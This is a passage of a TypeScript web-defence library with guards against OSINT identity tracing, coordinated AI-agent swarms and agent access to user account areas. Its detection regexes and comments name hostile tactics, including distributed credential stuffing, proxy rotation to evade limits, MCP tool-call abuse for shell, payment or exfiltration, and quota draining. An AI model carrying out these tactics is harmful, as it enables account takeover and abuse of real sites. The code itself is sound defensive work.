  exposed(/old\s+accounts?\s+(?:kept|forgotten|still\s+open)|unused\s+accounts?\s+(?:kept|open)/,
    "medium", "old/unused accounts still open",
    "Delete or lock down old accounts; each is a linkage + takeover point");
  exposed(/recovery\s+(?:email|phone)\s+(?:public|old|shared)|security\s+questions?\s+(?:real|true|public\s+answers?)/,
    "high", "recovery details guessable/public",
    "Private recovery email, random security-question answers stored in password manager");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/unique\s+usernames?|different\s+(?:handle|username)s?/, "medium",
    "no unique-username habit mentioned", "Different usernames/handles per service");
  missing(/alias|masked\s+email|email\s+aliases?|plus\s+addressing/, "medium",
    "no email alias/masking mentioned", "Email aliases per signup so breaches cannot link accounts");
  missing(/passkey|authenticator|webauthn/, "high",
    "no passkey/authenticator 2FA mentioned", "Passkeys/authenticator on email + key accounts");
  missing(/private\s+profiles?|friends[-\s]?only|privacy\s+settings?\s+(?:checked|reviewed|tight)/, "medium",
    "no private-profile/privacy-settings review mentioned",
    "Private profiles + review platform privacy settings regularly");
  missing(/broker\s+opt[-\s]?outs?|people[-\s]?search\s+(?:removal|opt[-\s]?out)|remove\s+(?:my\s+)?listings?/, "medium",
    "no data-broker opt-outs mentioned", "People-search/data-broker opt-outs, re-checked");
  missing(/breach\s+(?:alerts?|monitoring|check)|have\s+i\s+been\s+pwned|hibp/, "medium",
    "no breach monitoring mentioned", "Breach alerts for your emails; rotate fast when hit");
  missing(/strip\s+(?:exif|metadata)|metadata\s+(?:stripped|removed)|location\s+tagging\s+off/, "medium",
    "no photo metadata hygiene mentioned", "Strip EXIF/GPS and keep location tagging off");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class BlackTraceGuard {
  private options: BlackTraceOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  private probes = new Map<string, Map<string, number>>();
  constructor(options: BlackTraceOptions = {},
    alert: Alert = (m) => console.warn("[blacktrace]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectBlackTracePayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    if (/black[\s_-]?trace|dehashed|snusbase|intelx|pimeyes|clearview/i.test(ua)) {
      score = Math.max(score, 90); reasons.push("OSINT tracing tool user-agent");
    }
    // Identity-probing cap: many distinct emails/usernames probed by one
    // source in an hour is tracing/enumeration. Identities hashed only.
    const identities = new Set<string>();
    for (const m of text.matchAll(/[\w.+-]+@[\w-]+\.[\w.]+/g)) identities.add(m[0].toLowerCase());
    for (const m of text.matchAll(/(?:username|user|handle|target|email|phone)\s*[=:]\s*([\w.@+-]{3,64})/gi))
      identities.add(m[1].toLowerCase());
    if (identities.size) {
      const now = input.now ?? Date.now();
      const source = String(input.ip ?? "unknown");
      const seen = this.probes.get(source) ?? new Map<string, number>();
      for (const [hash, at] of seen) if (now - at > 3_600_000) seen.delete(hash);
      for (const id of identities) {
        seen.set(createHash("sha256").update(id).digest("hex").slice(0, 16), now);
      }
      this.probes.set(source, seen);
      const cap = this.options.maxDistinctIdentitiesPerHour ?? 20;
      if (seen.size > cap) {
        score = Math.max(score, 90);
        reasons.push(`identity probing cap exceeded (${seen.size} distinct identities/hour)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++;
    this.alert(`BLACKTRACE GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = [];
    const body = input.bodyText;
    if (/\b(?:identity\s+graph|linked\s+accounts?|black[\s_-]?trace\s+(?:report|result|profile))\b/i.test(body) &&
        (body.match(/\b(?:username|email|phone|address|location|account|profile)\b/gi) ?? []).length >= 4)
      reasons.push("identity-graph/linked-account profile in response");
    if (/\b(?:home\s+address|exact\s+location|live\s+location|family\s+members?|relatives?|workplace|employer)\s*[:=]/i.test(body) &&
        /[\w.+-]+@[\w-]+\.[\w.]+|(?:\+?\d[\d\s-]{7,}\d)/.test(body))
      reasons.push("personal address/location/family details with contact info in response");
    if (/\b(?:breach|leaked|combo\s*list)\b[^.\n]{0,100}\b(?:password|credential|hash)\s*[:=]/i.test(body))
      reasons.push("breach credential records in response");
    if (/\b(?:facial\s+recognition|face\s+match|reverse\s+image)\b[^.\n]{0,100}\b(?:match|identified|identity|profile|name)\b/i.test(body))
      reasons.push("face/reverse-image identification result in response");
    const emails = new Set((body.match(/[\w.+-]+@[\w-]+\.[\w.]+/g) ?? [])
      .map((e) => e.toLowerCase()));
    const cap = this.options.maxIdentitiesPerResponse ?? 10;
    if (emails.size > cap)
      reasons.push(`bulk personal emails in response (${emails.size})`);
    const attack = inspectBlackTracePayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("OSINT tracing pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`BLACKTRACE GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== AGENT SWARM GUARD: many AI agents acting as one attacker =====
// One agent is Agent Guard's job; a swarm splits the work — many agents,
// rotating IPs/fingerprints, each staying under per-IP limits while the
// group enumerates endpoints, stuffs credentials, drains AI cost or
// probes tools. Layers: (1) swarm-orchestration payload patterns,
// (2) identical payloads arriving from many sources, (3) one fingerprint
// behind many IPs, (4) synchronised hits on one sensitive path,
// (5) endpoint division across sources, (6) aggregate burst velocity,
// (7) response DLP for swarm tasking/node lists, (8) settings audit.
// Correlated swarms also feed the owner kill switch. Defence of your
// own site only; it never commands or attacks anyone else's agents.
export type AgentSwarmOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];            // own authorised multi-agent endpoints
  allowResponsePaths?: string[];
  windowMinutes?: number;           // correlation window, default 5
  maxSourcesPerPayload?: number;    // identical payload from N IPs, default 5
  maxIpsPerFingerprint?: number;    // default 5
  maxSourcesPerPathPerMinute?: number; // synchronised sensitive hits, default 8
  maxEndpointsPerSwarm?: number;    // endpoint division, default 10
  maxBurstPerMinute?: number;       // aggregate sensitive burst, default 25
  maxSourcesPerCategory?: number;   // many-at-a-time per agent category, default 6
};
export function inspectAgentSwarmPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:spawn|launch|deploy|orchestrat\w*|coordinate|command)\b[^.\n]{0,60}\b(?:\d+\s+)?(?:agents?|bots?|workers?|instances?)\b[^.\n]{0,80}\b(?:attack|scrape|probe|scan|stuff|flood|target|victim|bypass|enumerate|brute)/,
    95, "agent swarm orchestration against a target");
  hit(/\b(?:agent\s+swarm|botnet|swarm\s+attack|distributed\s+(?:agents?|bots?))\b[^.\n]{0,80}\b(?:attack|target|victim|flood|scrape|stuff|probe|bypass|ddos|credential)/,
    95, "agent swarm/botnet attack pattern");
  hit(/\b(?:rotate|rotating|pool\s+of)\b[^.\n]{0,40}\b(?:proxies|proxy|ips?|identities|fingerprints?|user[-\s]?agents?|accounts?)\b[^.\n]{0,80}\b(?:bypass|avoid|evade|rate[-\s]?limit|ban|detection|block)/,
    90, "proxy/IP/identity rotation to evade limits");
  hit(/\b(?:divide|split|share)\b[^.\n]{0,40}\b(?:targets?|endpoints?|wordlist|credentials?|accounts?|ranges?)\b[^.\n]{0,60}\b(?:agents?|bots?|workers?|instances?|between|among)\b/,
    90, "work division across swarm agents");
  hit(/\b(?:credential\s+stuffing|password\s+spraying|account\s+takeover)\b[^.\n]{0,60}\b(?:agents?|bots?|distributed|swarm|rotate|proxies)\b|\b(?:agents?|bots?)\b[^.\n]{0,60}\b(?:credential\s+stuffing|password\s+spraying)\b/,
    95, "distributed credential stuffing/spraying swarm");
  hit(/\b(?:mcp|tool[-\s]?call|function[-\s]?call)\b[^.\n]{0,80}\b(?:swarm|parallel\s+agents?|many\s+agents?|spawn|orchestrat\w*)\b[^.\n]{0,60}\b(?:shell|delete|transfer|payment|exfil\w*|bypass|admin)?\b/,
    85, "MCP/tool-call swarm abuse");
  hit(/\b(?:drain|exhaust|burn)\b[^.\n]{0,40}\b(?:api\s+credits?|tokens?|quota|budget|rate\s+limit)\b[^.\n]{0,60}\b(?:agents?|bots?|distributed|parallel|swarm)?\b/,
    85, "AI cost/quota draining swarm");
  hit(/\b(?:each\s+agent|every\s+agent|agents?\s+take\s+turns?|stay\s+under\s+the\s+(?:rate\s+)?limit|below\s+detection\s+threshold)\b/,
    80, "swarm staying under per-agent detection limits");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|detect|audit\s+(?:my|our|your\s+own)|my\s+own\s+agents?|authorised|authorized|kill\s+switch)\b/.test(body) &&
      !/\b(?:victim|target\s+site|their\s+site|attack\s+them)\b/.test(body))
    score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}

// Three practical swarm agent categories, tracked many-at-a-time:
// 1) Recon agents — probe/scan/enumerate/scrape/fingerprint.
// 2) Credential agents — login/signup/reset/stuffing/spraying/accounts.
// 3) Action/tool agents — AI prompts, MCP/tool calls, shell/delete/
//    payment/email/persistence actions.
export type AgentSwarmCategory = "recon" | "credential" | "action";
// The three agent categories shown as AI bot pictures in the preview:
// what each kind of agent does, and the defence that stops it.
export const AGENT_CATEGORY_INFO: Record<AgentSwarmCategory,
  { label: string; does: string; defence: string }> = {
  recon: { label: "Recon AI Bot",
    does: "Probes, scans, enumerates and scrapes to map your site, API and endpoints.",
    defence: "Behaviour scoring, endpoint-division and synchronised-hit correlation slow then block it." },
  credential: { label: "Credential AI Bot",
    does: "Stuffs and sprays logins, sign-ups and resets, and replays stolen sessions or codes.",
    defence: "Credential velocity limits, leaked-password checks, fresh 2FA and persistence MFA stop takeover." },
  action: { label: "Action / Tool AI Bot",
    does: "Calls AI/MCP tools to run shell, delete, pay, export data or plant persistence.",
    defence: "Tool-call patterns, user-access double proof, human approval and the owner kill switch stop it." },
};
export function classifyAgentSwarm(text: string, path = ""): AgentSwarmCategory[] {
  const body = (String(path || "") + "\n" + String(text || "")).toLowerCase();
  const categories: AgentSwarmCategory[] = [];
  if (/\b(?:recon|probe|probing|scan|scanning|port\s*scan|enumerate|enumeration|scrape|scraping|fingerprint|discover|map\s+(?:the\s+)?(?:site|api|endpoints?)|endpoint\s+discovery|crawl|subdomain|dns\s+(?:lookup|enumeration)|fuzz\w*|banner\s*grab\w*|directory\s*brute|osint|harvest\s+(?:urls?|links?|endpoints?))\b/.test(body))
    categories.push("recon");
  if (/\b(?:credential|password|login|log\s*in|signin|sign\s*in|signup|sign\s*up|register|reset|stuffing|spraying|account\s+takeover|brute[-\s]?force|otp|mfa\s*code|session\s*hijack|cookie\s*theft|token\s*replay|credential\s*harvest\w*)\b|\/(?:login|signin|signup|register|reset|account)(?:\/|\s|$)/.test(body))
    categories.push("credential");
  if (/\b(?:artex|autonomous\s+(?:hacking|pentest\w*|red[-\s]team)|side\s*door\s+(?:ai|agent)|tool[-\s]?call|function[-\s]?call|mcp|shell|bash|powershell|delete|payment|transfer|send\s+email|persistence|api\s+key|webhook|prompt|completion|agent\s+task|code\s*execution|run\s+(?:a\s+)?command|exfil\w*|export\s+data|file\s*upload|create\s+(?:api\s*key|webhook|user)|change\s+(?:password|email|payout)|refund|plugin\s*install)\b|\/(?:api\/)?(?:ai|llm|chat|agent|agents|mcp|tools?|checkout|payment)(?:\/|\s|$)/.test(body))
    categories.push("action");
  return categories;
}
export function auditAgentSwarmDefence(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/shared\s+(?:api\s+key|credential|token|account)\s+(?:for\s+)?(?:all\s+)?agents?|one\s+(?:key|token)\s+for\s+(?:every|all)\s+agents?/,
    "critical", "one shared credential for every agent",
    "Per-agent identity + short-lived scoped tokens; revoke one agent without breaking all");
  exposed(/unlimited\s+(?:agents?|parallel|concurrency|tool\s+calls?)|no\s+(?:agent\s+)?(?:limit|cap|quota)/,
    "critical", "unlimited agents/concurrency/tool calls",
    "Cap agents, concurrency, tool calls and spend per agent + globally");
  exposed(/agents?\s+(?:can|may)\s+(?:run\s+shell|execute\s+code|delete|pay|transfer|send\s+email)\s+without\s+(?:approval|review)|auto[-\s]?approve\s+(?:tool|agent)/,
    "critical", "dangerous agent tools without human approval",
    "Human approval for shell/delete/payment/email/persistence tool calls");
  exposed(/no\s+kill\s+switch|kill\s+switch\s+(?:off|disabled|missing)/,
    "high", "no agent kill switch",
    "Owner kill switch that pauses agents/tools while public pages stay up");
  exposed(/agents?\s+(?:share|pooled?)\s+(?:memory|context|secrets?)|shared\s+agent\s+memory\s+with\s+secrets?/,
    "high", "agents share memory/secrets",
    "Isolate agent memory/context; secrets server-side, never in shared prompts");
  exposed(/egress\s+(?:open|unrestricted|anywhere)|agents?\s+can\s+(?:call|fetch)\s+any\s+(?:url|host|api)/,
    "high", "agent egress unrestricted",
    "Egress allowlist for agent/tool traffic; block metadata/internal addresses");
  exposed(/prompt\s+injection\s+(?:ignored|not\s+handled|no\s+defence|no\s+defense)/,
    "high", "prompt injection not defended",
    "Treat tool/web content as untrusted; injection checks + least-privilege tools");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/per[-\s]?agent\s+(?:identity|tokens?|credentials?|keys?)|scoped\s+tokens?/, "high",
    "no per-agent identity/scoped tokens mentioned", "Per-agent identity, short-lived scoped tokens");
  missing(/tool\s+allowlist|allowlisted\s+tools?|least[-\s]?privilege\s+tools?/, "high",
    "no tool allowlist mentioned", "Tool allowlist per agent, least privilege by default");
  missing(/human\s+approval|approval\s+for\s+(?:dangerous|shell|payment|delete)/, "high",
    "no human approval for dangerous tools mentioned",
    "Human approval for shell/delete/payment/persistence actions");
  missing(/kill\s+switch/, "high",
    "no kill switch mentioned", "Owner kill switch + auto-engage on swarm signals");
  missing(/(?:rate|cost|spend|concurrency)\s+(?:caps?|limits?|quotas?)/, "medium",
    "no rate/cost/concurrency caps mentioned", "Per-agent + global rate, cost and concurrency caps");
  missing(/sandbox|isolated\s+(?:agents?|tools?|execution)/, "medium",
    "no agent/tool sandboxing mentioned", "Sandbox agent execution; no host credentials inside");
  missing(/audit\s+log|agent\s+logging|tool[-\s]?call\s+logs?/, "medium",
    "no agent audit logging mentioned", "Signed audit log of agent + tool-call activity");
  missing(/egress\s+allowlist|outbound\s+allowlist/, "medium",
    "no egress allowlist mentioned", "Egress allowlist for agent/tool network calls");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
const SWARM_SENSITIVE = /^\/(?:api\/)?(?:ai|llm|chat|agent|agents|mcp|admin|login|signin|signup|register|reset|account|settings|checkout|payment|tools?)(?:\/|$)/i;
export class AgentSwarmGuard {
  private options: AgentSwarmOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0, swarms: 0 };
  private events: { at: number; ip: string; fingerprint: string; path: string;
    payloadHash: string; sensitive: boolean; categories: AgentSwarmCategory[] }[] = [];
  private swarmUntil = 0;
  constructor(options: AgentSwarmOptions = {},
    alert: Alert = (m) => console.warn("[agent-swarm]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts, categories: this.categoryStats() }; }
  // Live picture of the three agent categories in the correlation
  // window: events + distinct sources each, and whether all three
  // categories are active at once (the many-at-a-time swarm signal).
  categoryStats(now = Date.now()): Record<AgentSwarmCategory,
      { events: number; sources: number }> & { allThreeActive: boolean } {
    const windowMs = Math.min(Math.max(this.options.windowMinutes ?? 5, 1), 60) * 60_000;
    const recent = this.events.filter((e) => now - e.at < windowMs);
    const out = {} as Record<AgentSwarmCategory, { events: number; sources: number }>;
    for (const category of ["recon", "credential", "action"] as const) {
      const inCategory = recent.filter((e) => e.categories.includes(category));
      out[category] = { events: inCategory.length,
        sources: new Set(inCategory.map((e) => e.ip)).size };
    }
    return { ...out, allThreeActive:
      out.recon.sources > 0 && out.credential.sources > 0 && out.action.sources > 0 };
  }
  isSwarm(now = Date.now()): boolean { return now < this.swarmUntil; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>;
      fingerprint?: string; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const now = input.now ?? Date.now();
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectAgentSwarmPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    const sensitive = SWARM_SENSITIVE.test(path) ||
      /\b(?:agent|mcp|tool[-\s]?call|prompt)\b/i.test(text);
    const payload = [input.query ?? "", input.bodyText ?? ""].join("\n").trim();
    const payloadHash = payload
      ? createHash("sha256").update(payload.toLowerCase()).digest("hex").slice(0, 16) : "";
    const ip = String(input.ip ?? "unknown");
    const fingerprint = input.fingerprint ??
      (ua ? createHash("sha256").update(ua).digest("hex").slice(0, 16) : "");
    if (sensitive) {
      const windowMs = Math.min(Math.max(this.options.windowMinutes ?? 5, 1), 60) * 60_000;
      this.events = this.events.filter((e) => now - e.at < windowMs);
      const duplicate = this.events.some((e) => e.ip === ip && e.path === path &&
        e.payloadHash === payloadHash && now - e.at < 2_000);
      const categories = classifyAgentSwarm(text, path);
      if (!duplicate) this.events.push({ at: now, ip, fingerprint, path, payloadHash, sensitive, categories });
      if (this.events.length > 5_000) this.events.splice(0, this.events.length - 5_000);
      const distinctIps = (list: typeof this.events) => new Set(list.map((e) => e.ip)).size;
      if (payloadHash) {
        const samePayload = this.events.filter((e) => e.payloadHash === payloadHash);
        if (distinctIps(samePayload) >= (this.options.maxSourcesPerPayload ?? 5)) {
          score = Math.max(score, 90);
          reasons.push(`identical payload from ${distinctIps(samePayload)} sources (swarm)`);
        }
      }
      if (fingerprint) {
        const sameFp = this.events.filter((e) => e.fingerprint === fingerprint);
        if (distinctIps(sameFp) >= (this.options.maxIpsPerFingerprint ?? 5)) {
          score = Math.max(score, 90);
          reasons.push(`one fingerprint behind ${distinctIps(sameFp)} IPs (swarm rotation)`);
        }
      }
      const recentPath = this.events.filter((e) => e.path === path && now - e.at < 60_000);
      if (distinctIps(recentPath) >= (this.options.maxSourcesPerPathPerMinute ?? 8)) {
        score = Math.max(score, 90);
        reasons.push(`synchronised swarm hits on ${path} from ${distinctIps(recentPath)} sources/minute`);
      }
      const endpoints = new Set(this.events.map((e) => e.path));
      if (endpoints.size >= (this.options.maxEndpointsPerSwarm ?? 10) &&
          distinctIps(this.events) >= 5) {
        score = Math.max(score, 90);
        reasons.push(`endpoint division across swarm (${endpoints.size} sensitive endpoints, ${distinctIps(this.events)} sources)`);
      }
      // Many-at-a-time per category: a swarm often fields all three
      // categories at once, each category staying quiet on its own.
      for (const category of ["recon", "credential", "action"] as const) {
        const inCategory = this.events.filter((e) => e.categories.includes(category));
        if (distinctIps(inCategory) >= (this.options.maxSourcesPerCategory ?? 6)) {
          score = Math.max(score, 90);
          reasons.push(`${category} agent swarm many-at-a-time (${distinctIps(inCategory)} sources in window)`);
        }
      }
      const activeCategories = new Set(this.events.flatMap((e) => e.categories));
      if (activeCategories.size === 3 && distinctIps(this.events) >= 6) {
        score = Math.max(score, 95);
        reasons.push("all three agent categories active at once (recon + credential + action swarm)");
      }
      const burst = this.events.filter((e) => now - e.at < 60_000);
      if (burst.length >= (this.options.maxBurstPerMinute ?? 25) && distinctIps(burst) >= 5) {
        score = Math.max(score, 90);
        reasons.push(`aggregate swarm burst (${burst.length} sensitive requests/minute, ${distinctIps(burst)} sources)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++; this.counts.swarms++;
    this.swarmUntil = now + 10 * 60_000;
    this.alert(`AGENT SWARM GUARD blocked ${path} from ${ip} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = [];
    const body = input.bodyText;
    if (/\b(?:agent\s+swarm|botnet|swarm\s+(?:task|plan|nodes?|agents?))\b[^.\n]{0,120}\b(?:target|attack|victim|assign|divide|rotate|proxy|credential)/i.test(body))
      reasons.push("swarm tasking/plan in response");
    const nodes = (body.match(/\b(?:agent|node|worker|bot)\s*(?:id)?\s*[:#]\s*[\w-]{3,}/gi) ?? []).length;
    if (nodes > 20) reasons.push(`bulk swarm node/agent list in response (${nodes})`);
    const attack = inspectAgentSwarmPayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("agent swarm pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`AGENT SWARM GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== USER ACCESS AGENT GUARD: extra security when agents touch user areas =====
// A human in a browser and an AI agent holding a stolen session cookie
// look similar to an app. This layer adds extra security specifically
// for agent access to user areas (/account, /settings, /profile,
// /billing by default): agent-like requests (agent/bot/tool user-agents,
// agent identity headers, headless/automation signals) must present
// BOTH a fresh signed user 2FA assertion (authenticator/passkey; email
// only if explicitly allowed) AND a fresh signed agent-identity
// assertion issued by your app for that user. Either alone is refused,
// assertion headers are stripped upstream, and identities are hashed
// in logs. Human browser traffic is unaffected. Fail-closed: with no
// keys configured, agent access to user areas is simply refused.
export type UserAccessAgentOptions = {
  mode?: "enforce" | "monitor";
  protectedPaths?: string[];
  freshMinutes?: number;
  allowEmailMethod?: boolean;
  assertionKeyEnv?: string;     // user 2FA assertion key (TWO_FACTOR_KEY)
  agentKeyEnv?: string;         // agent identity assertion key
};
export function signAgentAccessAssertion(key: string, agentHash: string,
    userHash: string, ts: number): string {
  return createHmac("sha256", key)
    .update(`agent-access.${agentHash}.${userHash}.${ts}`).digest("hex");
}
export function verifyAgentAccessAssertion(key: string, input: {
    agentHash?: string; userHash?: string; ts?: number; sig?: string;
    freshMinutes?: number; now?: number }): boolean {
  const now = input.now ?? Date.now();
  if (!key || !input.agentHash || !input.userHash || !input.ts || !input.sig) return false;
  if (Math.abs(now - input.ts) > (input.freshMinutes ?? 10) * 60_000) return false;
  const expected = signAgentAccessAssertion(key, input.agentHash, input.userHash, input.ts);
  return input.sig.length === expected.length &&
    timingSafeEqual(Buffer.from(input.sig), Buffer.from(expected));
}
export function isAgentLikeRequest(headers: Record<string, any> = {}): boolean {
  const ua = String(headers["user-agent"] ?? "").toLowerCase();
  if (/\b(?:ai[-\s]?agent|agent|bot|crawler|spider|mcp|automation|headless|playwright|puppeteer|selenium|python-requests|curl|wget|httpclient|okhttp)\b/.test(ua))
    return true;
  return Boolean(headers["x-agent-id"] || headers["x-xgo-agent-id"] ||
    headers["x-agent-name"] || headers["x-mcp-client"] || headers["x-tool-call"]);
}
export function auditUserAccessAgents(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/agents?\s+(?:can|may)\s+(?:access|open|use)\s+(?:user\s+)?(?:accounts?|settings|billing)\s+without\s+(?:2fa|mfa|approval|step[-\s]?up)/,
    "critical", "agents access user areas without 2FA/step-up",
    "Agent access to account/settings/billing needs fresh user 2FA + signed agent identity");
  exposed(/shared\s+(?:session|cookie|token)\s+(?:with|for)\s+agents?|agents?\s+(?:use|share)\s+(?:the\s+)?user'?s?\s+(?:session|cookie|password)/,
    "critical", "agents share the user's session/password",
    "Never share user sessions/passwords with agents; scoped short-lived agent tokens only");
  exposed(/agents?\s+(?:can|may)\s+(?:change|reset)\s+(?:password|email|payout|billing)\s+without\s+(?:approval|2fa|confirmation)/,
    "critical", "agents change password/email/payout without approval",
    "Human approval + fresh 2FA for password/email/payout/billing changes by agents");
  exposed(/no\s+(?:agent\s+)?(?:identity|audit|logging)\s+for\s+agent\s+access|agent\s+access\s+(?:not\s+logged|unlogged|anonymous)/,
    "high", "agent user-access is anonymous/unlogged",
    "Signed per-agent identity + audit log for every agent user-area access");
  exposed(/long[-\s]?lived\s+agent\s+(?:tokens?|keys?)|agent\s+tokens?\s+(?:never\s+expire|no\s+expiry)/,
    "high", "long-lived agent tokens",
    "Short-lived (minutes) scoped agent assertions, revocable per agent + user");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/(?:fresh\s+)?(?:2fa|mfa|passkey)[^.\n]{0,60}agent|agent[^.\n]{0,60}(?:fresh\s+)?(?:2fa|mfa|passkey)/, "high",
    "no fresh 2FA for agent user-access mentioned",
    "Fresh authenticator/passkey 2FA before an agent touches user areas");
  missing(/signed\s+agent\s+(?:identity|assertion)|per[-\s]?agent\s+identity/, "high",
    "no signed agent identity mentioned", "Signed per-agent identity assertion bound to the user");
  missing(/human\s+approval|user\s+confirmation\s+for\s+agent/, "medium",
    "no human approval for sensitive agent actions mentioned",
    "Human approval for password/email/payout/billing/API-key agent actions");
  missing(/revoke|revocation|kill\s+switch/, "medium",
    "no agent revocation/kill switch mentioned", "Revoke an agent instantly; owner kill switch");
  missing(/audit\s+log|agent\s+access\s+log/, "medium",
    "no agent access audit log mentioned", "Audit log of agent user-area access (hashed identities)");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class UserAccessAgentGuard {
  private options: UserAccessAgentOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, agentAllowed: 0 };
  constructor(options: UserAccessAgentOptions = {},
    alert: Alert = (m) => console.warn("[user-access-agent]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  decide(input: { ip?: string; path?: string; headers?: Record<string, any>;
      now?: number }): { allow: boolean; status?: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    const protectedPaths = this.options.protectedPaths ??
      ["/account", "/settings", "/profile", "/billing"];
    if (!protectedPaths.some((prefix) =>
        path === normalizePath(prefix) ||
        path.startsWith(normalizePath(prefix) + "/"))) {
      this.counts.allowed++; return { allow: true, reasons: [] };
    }
    const headers = input.headers ?? {};
    if (!isAgentLikeRequest(headers)) {
      this.counts.allowed++; return { allow: true, reasons: [] };
    }
    const now = input.now ?? Date.now();
    const freshMinutes = this.options.freshMinutes ?? 10;
    const userHash = String(headers["x-xgo-2fa-user"] ?? "");
    const userOk = verifyTwoFactorAssertion(
      process.env[this.options.assertionKeyEnv ?? "TWO_FACTOR_KEY"] ?? "", {
        userHash,
